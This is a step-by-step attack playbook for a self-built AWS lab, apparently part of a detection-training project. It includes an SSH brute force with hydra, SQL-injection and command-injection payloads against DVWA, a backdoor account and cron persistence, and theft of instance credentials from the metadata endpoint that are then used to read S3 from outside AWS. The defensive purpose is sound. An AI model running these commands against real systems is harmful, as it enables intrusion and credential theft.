# Attack playbook (run from Kali, against YOUR lab victim only)

Rules for every run:
- Target only the `victim_public_ip` Terraform printed. Its security group only accepts your IP.
- No DoS or flooding (AWS penetration testing policy). Keep the rates below.
- Write down the start/end time of each stage in UTC. Your incident report timeline is built from it.

```bash
export VICTIM=<victim_public_ip>
date -u   # note it
```

Wait about 5 minutes after `terraform apply` for the setup script to finish. Check it from your laptop with
`aws ssm start-session --target <instance_id>`, then run `sudo tail /var/log/cloudsentinel-setup.log`.
You're waiting for `CLOUDSENTINEL SETUP COMPLETE`.

---

## Stage 1: Recon (T1046) → NET-001
```bash
sudo nmap -sS -T3 --top-ports 200 $VICTIM
nmap -sV -p 22,80 $VICTIM
```
Expect: 22 and 80 open, the rest filtered. Flow logs record the REJECTs.

## Stage 2: SSH brute force (T1110.001) → SSH-001, SSH-002
```bash
hydra -l devops -P attack/wordlist.txt -t 4 -W 1 ssh://$VICTIM
ssh devops@$VICTIM          # log in with the password hydra found
```

## Stage 3: Web exploitation (T1190, T1059.004) → WEB-001, HOST-001
1. Open `http://$VICTIM/setup.php` and click **Create / Reset Database**.
2. Log in as `admin` / `password` and set **DVWA Security** to **Low**.
3. SQL injection: go to the SQL Injection page and enter `1' UNION SELECT user, password FROM users-- -`
4. Command injection: go to the Command Injection page and enter, one at a time:
   - `127.0.0.1; whoami`
   - `127.0.0.1; id; uname -a`
   - `127.0.0.1; cat /etc/passwd`

## Stage 4: Persistence (T1136.001, T1053.003) → HOST-002, HOST-003
In your SSH session as devops:
```bash
sudo useradd -m -s /bin/bash support-backup          # "backdoor" account
echo 'echo beacon >> /tmp/.cache_check' > /tmp/.update.sh && chmod +x /tmp/.update.sh
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.update.sh") | crontab -
```
This is harmless on purpose. The cron job only appends a word to a file.

## Stage 5: Cloud pivot with stolen instance credentials (T1552.005) → CLOUD-001, CLOUD-002
Still in the SSH session (IMDSv1 is on in the vulnerable run):
```bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/cloudsentinel-victim-role
```
Copy AccessKeyId, SecretAccessKey and Token. Then, **on Kali** (so the calls come from outside AWS):
```bash
export AWS_ACCESS_KEY_ID=...  AWS_SECRET_ACCESS_KEY=...  AWS_SESSION_TOKEN=...  AWS_DEFAULT_REGION=ap-southeast-2
aws sts get-caller-identity
aws s3 ls
aws s3 ls s3://<decoy_bucket> --recursive
aws s3 cp s3://<decoy_bucket>/config/prod.env -
# enumeration: these should mostly fail with AccessDenied
for c in "iam list-users" "iam list-roles" "ec2 describe-instances" "secretsmanager list-secrets" \
         "lambda list-functions" "rds describe-db-instances" "kms list-keys" "dynamodb list-tables" \
         "ec2 describe-vpcs" "iam list-access-keys" "iam get-account-authorization-details"; do
  aws $c >/dev/null 2>&1; echo "$c -> $?"; sleep 1
done
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
```

---

## Collect and detect
CloudTrail takes about 5–15 minutes to deliver to S3. Then run:
```bash
cd infra && terraform output -raw pull_logs | bash      # aws s3 sync ... ./logs
cd ../detections
python run_local.py ../infra/logs --var VICTIM_IPS=<victim_public_ip>,<victim_private_ip>
```
The private IP is in the EC2 console, or run `terraform state show aws_instance.victim | grep private_ip`.

## Contain (do these and document them in the report)
1. IAM → Roles → cloudsentinel-victim-role → **Revoke active sessions**
2. Delete the `support-backup` user and the cron entry, and lock `devops`
3. Hardened re-test: `terraform apply -var lab_vulnerable=false`, run stages 2 and 5 again, and show that they fail

## Tear down when done
```bash
cd infra && terraform destroy
```
